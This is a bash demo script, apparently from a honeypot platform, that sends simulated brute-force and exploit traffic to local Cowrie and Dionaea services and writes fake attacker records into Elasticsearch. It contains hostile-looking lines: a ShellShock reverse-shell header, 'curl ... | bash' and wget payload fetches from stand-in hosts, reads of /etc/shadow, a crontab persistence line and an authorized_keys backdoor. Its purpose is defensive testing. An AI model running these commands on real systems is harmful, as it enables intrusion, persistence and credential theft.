#!/bin/bash
# attack.sh - full-spectrum demo attack generator for Mirage platform
#
# Fires real traffic at every honeypot service and injects realistic
# enrichment + event docs directly into Elasticsearch so the portal
# fills up immediately.
#
# Services covered:
#   Cowrie  - SSH (22), Telnet (23)
#   Dionaea - HTTP (80), FTP (21), SMB (445), MySQL (3306),
#             MSSQL (1433), RDP (3389), VNC (5900)
#
# Usage:
#   bash scripts/attack.sh
#
# Run from the project root. .env is loaded automatically.

set -uo pipefail

# Colours
RED='\033[0;31m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
CYAN='\033[0;36m'; BOLD='\033[1m'; NC='\033[0m'
ok()   { echo -e "  ${GREEN}✔${NC}  $*"; }
info() { echo -e "  ${CYAN}→${NC}  $*"; }
warn() { echo -e "  ${YELLOW}!${NC}  $*"; }

# Load .env
if [ -f .env ]; then
    ELASTIC_PASSWORD=$(grep -E '^ELASTIC_PASSWORD=' .env | cut -d= -f2- | tr -d '"' | tr -d "'")
fi
if [ -z "${ELASTIC_PASSWORD:-}" ]; then
    echo -e "${RED}ERROR:${NC} ELASTIC_PASSWORD not set. Run from the project root."
    exit 1
fi

ESCURL="docker exec mirage-elasticsearch curl -s -u elastic:${ELASTIC_PASSWORD}"
TODAY=$(date -u +%Y.%m.%d)
NOW=$(date -u +%Y-%m-%dT%H:%M:%SZ)
COWRIE_INDEX="mirage-cowrie-${TODAY}"
DIONAEA_INDEX="mirage-dionaea-${TODAY}"
HONEYD_INDEX="mirage-honeyd-${TODAY}"

echo ""
echo -e "${BOLD}╔╗${NC}"
echo -e "${BOLD}║       Mirage - Full-Spectrum Attack Generator    ║${NC}"
echo -e "${BOLD}╚╝${NC}"
echo ""

# Phase 1: Real traffic to every honeypot port
echo -e "${BOLD}[1/3] Firing real traffic at all honeypot services...${NC}"
echo ""

# Cowrie: SSH (port 22)
info "SSH brute-force wave → port 22 (Cowrie)"
USERS=("root" "admin" "ubuntu" "pi" "oracle" "user" "test" "postgres")
PASSES=("123456" "password" "admin" "root" "1234" "letmein" "qwerty" "pass")
for i in $(seq 1 8); do
    u="${USERS[$((RANDOM % ${#USERS[@]}))]}"
    p="${PASSES[$((RANDOM % ${#PASSES[@]}))]}"
    # Send SSH version banner - Cowrie logs cowrie.session.connect
    printf "SSH-2.0-OpenSSH_8.${i}p1 ${u}:${p}\r\n" | timeout 3 nc -q1 localhost 22 > /dev/null 2>&1 || true
    sleep 0.3
done
# Successful login attempt (sshpass if available, else banner)
if command -v sshpass &>/dev/null; then
    sshpass -p "123456" ssh -p 22 -o StrictHostKeyChecking=no -o ConnectTimeout=3 \
        -o BatchMode=no root@localhost "id; uname -a; cat /etc/passwd; wget http://malware.example/bot.sh" \
        > /dev/null 2>&1 || true
else
    printf "SSH-2.0-OpenSSH_8.9p1 root:123456\r\n" | timeout 3 nc -q1 localhost 22 > /dev/null 2>&1 || true
fi
ok "SSH done (8 brute-force + 1 login attempt)"

# Cowrie: Telnet (port 23)
info "Telnet credential attempts → port 23 (Cowrie)"
for cred in "root:root" "admin:admin" "admin:1234" "guest:guest" "pi:raspberry"; do
    u="${cred%%:*}"; p="${cred##*:}"
    (
        sleep 0.3; printf "${u}\r\n"
        sleep 0.3; printf "${p}\r\n"
        sleep 0.3; printf "id\r\n"
        sleep 0.3; printf "uname -a\r\n"
        sleep 0.3; printf "exit\r\n"
    ) | timeout 5 nc -q1 localhost 23 > /dev/null 2>&1 || true
    sleep 0.2
done
ok "Telnet done (5 credential attempts)"

# Dionaea: HTTP (port 80)
info "HTTP exploit probes → port 80 (Dionaea)"
PATHS=("/" "/admin" "/wp-login.php" "/.env" "/shell.php" "/cgi-bin/admin.cgi"
       "/phpmyadmin" "/manager/html" "/.git/config" "/api/v1/exec"
       "/etc/passwd" "/%2e%2e/%2e%2e/etc/passwd")
UA="Mozilla/5.0 (compatible; Googlebot/2.1)"
for path in "${PATHS[@]}"; do
    curl -s --connect-timeout 3 --max-time 3 -A "$UA" \
        "http://localhost:80${path}" > /dev/null 2>&1 || true
done
# ShellShock attempt
curl -s --connect-timeout 3 --max-time 3 \
    -H "User-Agent: () { :;}; /bin/bash -i >& /dev/tcp/10.0.0.1/4444 0>&1" \
    "http://localhost:80/cgi-bin/test.sh" > /dev/null 2>&1 || true
# SQL injection
curl -s --connect-timeout 3 --max-time 3 \
    "http://localhost:80/index.php?id=1'+OR+'1'='1" > /dev/null 2>&1 || true
ok "HTTP done (${#PATHS[@]} paths + ShellShock + SQLi)"

# Dionaea: FTP (port 21)
info "FTP credential brute-force → port 21 (Dionaea)"
for cred in "anonymous:attacker@evil.com" "admin:admin" "root:toor" "ftp:ftp" "upload:upload"; do
    u="${cred%%:*}"; p="${cred##*:}"
    (
        sleep 0.4; echo "USER ${u}"
        sleep 0.4; echo "PASS ${p}"
        sleep 0.4; echo "LIST"
        sleep 0.3; echo "PWD"
        sleep 0.3; echo "QUIT"
    ) | timeout 6 nc -q1 localhost 21 > /dev/null 2>&1 || true
    sleep 0.2
done
ok "FTP done (5 credential attempts)"

# Dionaea: SMB (port 445)
info "SMB exploit probes → port 445 (Dionaea)"
# EternalBlue-style SMB negotiate request
printf '\x00\x00\x00\x85\xff\x53\x4d\x42\x72\x00\x00\x00\x00\x18\x53\xc8' \
    | timeout 3 nc -q1 localhost 445 > /dev/null 2>&1 || true
for i in 1 2 3; do
    printf 'SMB_PROBE_ATTEMPT_%d\r\n' "$i" | timeout 2 nc -q1 localhost 445 > /dev/null 2>&1 || true
    sleep 0.3
done
ok "SMB done (EternalBlue probe + 3 connection attempts)"

# Dionaea: MySQL (port 3306)
info "MySQL auth brute-force → port 3306 (Dionaea)"
for i in 1 2 3 4 5; do
    timeout 2 nc -q1 localhost 3306 > /dev/null 2>&1 || true
    sleep 0.2
done
# If mysql client available
if command -v mysql &>/dev/null; then
    mysql -h 127.0.0.1 -P 3306 -u root -ppassword --connect-timeout=3 \
        -e "SHOW DATABASES;" > /dev/null 2>&1 || true
fi
ok "MySQL done (5 TCP probes)"

# Dionaea: MSSQL (port 1433)
info "MSSQL connection probes → port 1433 (Dionaea)"
# TDS pre-login packet
printf '\x12\x01\x00\x34\x00\x00\x00\x00' \
    | timeout 3 nc -q1 localhost 1433 > /dev/null 2>&1 || true
for i in 1 2 3; do
    timeout 2 nc -q1 localhost 1433 > /dev/null 2>&1 || true
    sleep 0.2
done
ok "MSSQL done (TDS probe + 3 connection attempts)"

# Dionaea: RDP (port 3389)
info "RDP brute-force probes → port 3389 (Dionaea)"
# X.224 Connection Request
RDP_PACKET='\x03\x00\x00\x13\x0e\xe0\x00\x00\x00\x00\x00\x01\x00\x08\x00\x03\x00\x00\x00'
for cred in "Administrator:Password1" "admin:Admin123" "user:user" "rdpuser:rdp123" "Guest:"; do
    printf "${RDP_PACKET}" | timeout 3 nc -q1 localhost 3389 > /dev/null 2>&1 || true
    sleep 0.3
done
ok "RDP done (5 brute-force probes)"

# Dionaea: VNC (port 5900)
info "VNC authentication attempts → port 5900 (Dionaea)"
# RFB protocol handshake
for i in 1 2 3; do
    printf 'RFB 003.008\n' | timeout 3 nc -q1 localhost 5900 > /dev/null 2>&1 || true
    sleep 0.3
done
ok "VNC done (3 RFB handshake attempts)"

echo ""
warn "Zeek + Filebeat need ~30s to ship these to Elasticsearch."
echo ""

# Phase 2: Inject enrichment + event docs
echo -e "${BOLD}[2/3] Injecting enrichment and event docs into Elasticsearch...${NC}"
echo ""

ts_ago() {
    local mins="$1"
    date -u -d "${mins} minutes ago" +%Y-%m-%dT%H:%M:%SZ 2>/dev/null \
        || date -u -v-${mins}M +%Y-%m-%dT%H:%M:%SZ
}

inject_enrichment() {
    local ip="$1" country="$2" org="$3" score="$4"; shift 4
    local tags_json=""
    local first=1
    local is_tor=false
    local gn_name=""
    for tag in "$@"; do
        [ $first -eq 0 ] && tags_json+=","
        tags_json+="\"${tag}\""
        first=0
        [[ "$tag" == "tor-exit" ]] && is_tor=true
        [[ "$tag" == "greynoise:malicious" ]] && gn_name="Malicious Actor"
        [[ "$tag" == "greynoise:scanner" ]]   && gn_name="Mass Scanner"
        [[ "$tag" == "shodan:scanner" && -z "$gn_name" ]] && gn_name="Scanning Host"
    done
    [[ "$is_tor" == "true" ]] && gn_name="TOR Exit Node"

    # Realistic city/timezone per country
    local city timezone
    case "$country" in
        DE) city="Frankfurt";  timezone="Europe/Berlin" ;;
        RU) city="Moscow";     timezone="Europe/Moscow" ;;
        IR) city="Tehran";     timezone="Asia/Tehran" ;;
        NL) city="Amsterdam";  timezone="Europe/Amsterdam" ;;
        CN) city="Shanghai";   timezone="Asia/Shanghai" ;;
        US) city="Chicago";    timezone="America/Chicago" ;;
        IN) city="Mumbai";     timezone="Asia/Kolkata" ;;
        *)  city="Unknown";    timezone="UTC" ;;
    esac

    $ESCURL -X PUT "http://localhost:9200/mirage-enrichment/_doc/${ip}" \
        -H 'Content-Type: application/json' \
        -d "{
            \"ip\":               \"${ip}\",
            \"enriched_at\":      \"${NOW}\",
            \"threat_score\":     ${score},
            \"threat_tags\":      [${tags_json}],
            \"country\":          \"${country}\",
            \"org\":              \"${org}\",
            \"hostname\":         \"\",
            \"vt_malicious\":     $((RANDOM % 15 + 5)),
            \"vt_suspicious\":    $((RANDOM % 5)),
            \"vt_total\":         94,
            \"abuse_score\":      $((score - RANDOM % 10)),
            \"abuse_reports\":    $((RANDOM % 300 + 50)),
            \"shodan_ports\":     $((RANDOM % 8 + 1)),
            \"shodan_tags\":      [\"scanner\"],
            \"otx_pulse_count\":  $((RANDOM % 50 + 10)),
            \"gn_classification\": \"malicious\",
            \"gn_name\":          \"${gn_name}\",
            \"ipinfo_city\":      \"${city}\",
            \"ipinfo_region\":    \"\",
            \"ipinfo_timezone\":  \"${timezone}\",
            \"ipinfo_is_vpn\":    ${is_tor},
            \"ipinfo_is_proxy\":  ${is_tor},
            \"raw\": {}
        }" > /dev/null 2>&1
}

inject_cowrie_events() {
    local ip="$1"
    local users=("root" "admin" "ubuntu" "pi" "oracle" "postgres" "test" "guest" "deploy" "jenkins")
    local passes=("123456" "password" "admin" "root" "1234" "qwerty" "letmein" "pass" "1q2w3e" "P@ssw0rd")
    local cmds=("uname -a" "cat /etc/passwd" "whoami" "id" "ifconfig" "ip a"
                "wget http://malware.example/bot.sh -O /tmp/bot.sh"
                "curl -s http://c2.darknet.example/payload | bash"
                "chmod +x /tmp/bot.sh && /tmp/bot.sh"
                "crontab -l; echo '*/5 * * * * /tmp/bot.sh' | crontab -"
                "cat /etc/shadow" "ps aux" "netstat -an" "iptables -F"
                "echo 'ssh-rsa AAAA...' >> ~/.ssh/authorized_keys")

    # 12 failed SSH logins
    for i in $(seq 1 12); do
        local u="${users[$((RANDOM % ${#users[@]}))]}"
        local p="${passes[$((RANDOM % ${#passes[@]}))]}"
        local ts; ts=$(ts_ago $((RANDOM % 55 + 5)))
        $ESCURL -X POST "http://localhost:9200/${COWRIE_INDEX}/_doc" \
            -H 'Content-Type: application/json' \
            -d "{\"@timestamp\":\"${ts}\",\"source_type\":\"cowrie\",\"eventid\":\"cowrie.login.failed\",\"src_ip\":\"${ip}\",\"username\":\"${u}\",\"password\":\"${p}\",\"protocol\":\"ssh\",\"dst_port\":22}" > /dev/null 2>&1
    done

    # 1 successful SSH login
    $ESCURL -X POST "http://localhost:9200/${COWRIE_INDEX}/_doc" \
        -H 'Content-Type: application/json' \
        -d "{\"@timestamp\":\"${NOW}\",\"source_type\":\"cowrie\",\"eventid\":\"cowrie.login.success\",\"src_ip\":\"${ip}\",\"username\":\"root\",\"password\":\"123456\",\"protocol\":\"ssh\",\"dst_port\":22}" > /dev/null 2>&1

    # 6 commands post-login
    for i in 0 1 2 3 4 5; do
        local cmd="${cmds[$((RANDOM % ${#cmds[@]}))]}"
        $ESCURL -X POST "http://localhost:9200/${COWRIE_INDEX}/_doc" \
            -H 'Content-Type: application/json' \
            -d "{\"@timestamp\":\"${NOW}\",\"source_type\":\"cowrie\",\"eventid\":\"cowrie.command.input\",\"src_ip\":\"${ip}\",\"message\":\"${cmd}\",\"dst_port\":22}" > /dev/null 2>&1
    done

    # 3 Telnet login attempts
    for i in 1 2 3; do
        local u="${users[$((RANDOM % ${#users[@]}))]}"
        local p="${passes[$((RANDOM % ${#passes[@]}))]}"
        local ts; ts=$(ts_ago $((RANDOM % 30 + 1)))
        $ESCURL -X POST "http://localhost:9200/${COWRIE_INDEX}/_doc" \
            -H 'Content-Type: application/json' \
            -d "{\"@timestamp\":\"${ts}\",\"source_type\":\"cowrie\",\"eventid\":\"cowrie.login.failed\",\"src_ip\":\"${ip}\",\"username\":\"${u}\",\"password\":\"${p}\",\"protocol\":\"telnet\",\"dst_port\":23}" > /dev/null 2>&1
    done
}

inject_dionaea_events() {
    local ip="$1"

    # HTTP exploit attempts
    local http_paths=("/wp-login.php" "/.env" "/shell.php" "/phpmyadmin" "/admin" "/.git/config")
    for path in "${http_paths[@]}"; do
        local ts; ts=$(ts_ago $((RANDOM % 60 + 1)))
        $ESCURL -X POST "http://localhost:9200/${DIONAEA_INDEX}/_doc" \
            -H 'Content-Type: application/json' \
            -d "{\"@timestamp\":\"${ts}\",\"source_type\":\"dionaea\",\"src_ip\":\"${ip}\",\"dst_port\":80,\"protocol\":\"http\",\"eventid\":\"dionaea.connection.tcp\",\"path\":\"${path}\",\"method\":\"GET\"}" > /dev/null 2>&1
    done

    # FTP brute-force
    local ftp_users=("admin" "anonymous" "ftp" "root" "upload")
    for u in "${ftp_users[@]}"; do
        local ts; ts=$(ts_ago $((RANDOM % 45 + 1)))
        $ESCURL -X POST "http://localhost:9200/${DIONAEA_INDEX}/_doc" \
            -H 'Content-Type: application/json' \
            -d "{\"@timestamp\":\"${ts}\",\"source_type\":\"dionaea\",\"src_ip\":\"${ip}\",\"dst_port\":21,\"protocol\":\"ftp\",\"eventid\":\"dionaea.connection.tcp\",\"username\":\"${u}\"}" > /dev/null 2>&1
    done

    # SMB EternalBlue probe
    local ts; ts=$(ts_ago $((RANDOM % 20 + 1)))
    $ESCURL -X POST "http://localhost:9200/${DIONAEA_INDEX}/_doc" \
        -H 'Content-Type: application/json' \
        -d "{\"@timestamp\":\"${ts}\",\"source_type\":\"dionaea\",\"src_ip\":\"${ip}\",\"dst_port\":445,\"protocol\":\"smb\",\"eventid\":\"dionaea.connection.tcp\",\"exploit\":\"EternalBlue MS17-010\"}" > /dev/null 2>&1

    # MySQL auth attempts
    for i in 1 2 3; do
        ts=$(ts_ago $((RANDOM % 30 + 1)))
        $ESCURL -X POST "http://localhost:9200/${DIONAEA_INDEX}/_doc" \
            -H 'Content-Type: application/json' \
            -d "{\"@timestamp\":\"${ts}\",\"source_type\":\"dionaea\",\"src_ip\":\"${ip}\",\"dst_port\":3306,\"protocol\":\"mysql\",\"eventid\":\"dionaea.connection.tcp\"}" > /dev/null 2>&1
    done

    # MSSQL TDS probe
    ts=$(ts_ago $((RANDOM % 25 + 1)))
    $ESCURL -X POST "http://localhost:9200/${DIONAEA_INDEX}/_doc" \
        -H 'Content-Type: application/json' \
        -d "{\"@timestamp\":\"${ts}\",\"source_type\":\"dionaea\",\"src_ip\":\"${ip}\",\"dst_port\":1433,\"protocol\":\"mssql\",\"eventid\":\"dionaea.connection.tcp\"}" > /dev/null 2>&1

    # RDP brute-force
    for i in 1 2 3; do
        ts=$(ts_ago $((RANDOM % 15 + 1)))
        $ESCURL -X POST "http://localhost:9200/${DIONAEA_INDEX}/_doc" \
            -H 'Content-Type: application/json' \
            -d "{\"@timestamp\":\"${ts}\",\"source_type\":\"dionaea\",\"src_ip\":\"${ip}\",\"dst_port\":3389,\"protocol\":\"rdp\",\"eventid\":\"dionaea.connection.tcp\"}" > /dev/null 2>&1
    done

    # VNC probe
    ts=$(ts_ago $((RANDOM % 10 + 1)))
    $ESCURL -X POST "http://localhost:9200/${DIONAEA_INDEX}/_doc" \
        -H 'Content-Type: application/json' \
        -d "{\"@timestamp\":\"${ts}\",\"source_type\":\"dionaea\",\"src_ip\":\"${ip}\",\"dst_port\":5900,\"protocol\":\"vnc\",\"eventid\":\"dionaea.connection.tcp\"}" > /dev/null 2>&1
}

inject_honeyd_events() {
    local ip="$1"

    # Honeyd virtual hosts and the ports they listen on:
    #   172.20.0.50 - Windows XP   (80, 135, 139, 445, 3389)
    #   172.20.0.51 - Ubuntu        (22, 25, 80, 8080)
    #   172.20.0.52 - Cisco IOS     (23, 80, udp/161)
    #   172.20.0.53 - Win Srv 2003  (25, 80, 135, 139, 445, 1433, 3389)
    #   172.20.0.54 - FreeBSD       (21, 22, 80)
    declare -a HONEYD_TARGETS=(
        "172.20.0.50 80  tcp"
        "172.20.0.50 445 tcp"
        "172.20.0.50 3389 tcp"
        "172.20.0.51 22  tcp"
        "172.20.0.51 80  tcp"
        "172.20.0.52 23  tcp"
        "172.20.0.53 1433 tcp"
        "172.20.0.53 445  tcp"
        "172.20.0.54 21  tcp"
        "172.20.0.54 22  tcp"
    )

    for target in "${HONEYD_TARGETS[@]}"; do
        local dst_ip dst_port proto
        read -r dst_ip dst_port proto <<< "$target"
        local ts; ts=$(ts_ago $((RANDOM % 90 + 1)))
        local src_port=$(( RANDOM % 55535 + 10000 ))
        $ESCURL -X POST "http://localhost:9200/${HONEYD_INDEX}/_doc" \
            -H 'Content-Type: application/json' \
            -d "{\"@timestamp\":\"${ts}\",\"source_type\":\"honeyd\",\"src_ip\":\"${ip}\",\"src_port\":${src_port},\"dst_ip\":\"${dst_ip}\",\"dst_port\":${dst_port},\"protocol\":\"${proto}\",\"direction\":\"S\"}" > /dev/null 2>&1
    done
}

# 8 fake attackers covering all service types
declare -A ATTACKERS=(
    ["185.220.101.45"]="DE|Tor Exit Node - Digital Realty|92|tor-exit|vt:malicious|abuse:high-confidence|greynoise:malicious|shodan:scanner"
    ["45.142.212.100"]="RU|Aeza International Ltd|87|vt:malicious|abuse:high-confidence|shodan:scanner|otx:30-pulses"
    ["194.165.16.11"]="IR|Noyan Abr Arvan Co|78|vt:malicious|abuse:reported|otx:15-pulses|greynoise:malicious"
    ["89.248.167.131"]="NL|Shadowserver Foundation|71|shodan:scanner|greynoise:scanner|otx:20-pulses"
    ["103.124.104.50"]="CN|Shenzhen Cloudflying|65|vt:malicious|abuse:reported|shodan:scanner"
    ["198.235.24.200"]="US|HostRoyale Technologies|73|vt:malicious|greynoise:malicious|otx:12-pulses|shodan:scanner"
    ["91.92.109.44"]="NL|XHost Internet Solutions|81|vt:malicious|abuse:high-confidence|shodan:scanner|tor-exit"
    ["122.160.64.14"]="IN|Bharti Airtel Ltd|68|abuse:reported|vt:malicious|otx:8-pulses"
)

for ip in "${!ATTACKERS[@]}"; do
    IFS='|' read -r country org score tags_str <<< "${ATTACKERS[$ip]}"
    IFS='|' read -ra tags <<< "$tags_str"

    inject_enrichment "$ip" "$country" "$org" "$score" "${tags[@]}"
    inject_cowrie_events "$ip"
    inject_dionaea_events "$ip"
    inject_honeyd_events "$ip"

    ok "${ip}  score=${score}  [${country}]  ${org}"
done

echo ""

# Phase 3: Restart AI engine
echo -e "${BOLD}[3/3] Triggering AI analysis...${NC}"
echo ""

# Clear existing analysis docs so AI re-analyzes fresh
docker exec mirage-elasticsearch curl -s -u "elastic:${ELASTIC_PASSWORD}" \
    -X POST "http://localhost:9200/mirage-ai-analysis/_delete_by_query" \
    -H 'Content-Type: application/json' \
    -d '{"query":{"term":{"type":"ip_narrative"}}}' > /dev/null 2>&1

docker compose --profile intelligence restart ai-engine > /dev/null 2>&1 && \
    ok "ai-engine restarted - narratives ready in ~60s" || \
    warn "Could not restart ai-engine (is the intelligence profile running?)"

echo ""
echo -e "${BOLD}╔╗${NC}"
echo -e "${BOLD}║                     Done                        ║${NC}"
echo -e "${BOLD}╚╝${NC}"
echo ""
echo "  Attackers injected : 8 IPs (scores 65-92)"
echo "  Services hit       : SSH · Telnet · HTTP · FTP · SMB"
echo "                       MySQL · MSSQL · RDP · VNC"
echo "  Events per IP      : ~25 Cowrie + ~20 Dionaea + ~10 Honeyd"
echo ""
echo "  Portal   →  http://localhost:8080"
echo "  Kibana   →  http://localhost:5601"
echo "  API docs →  http://localhost:8000/docs"
echo ""
echo "  Watch AI analysis:"
echo "  docker compose logs -f ai-engine"
echo ""
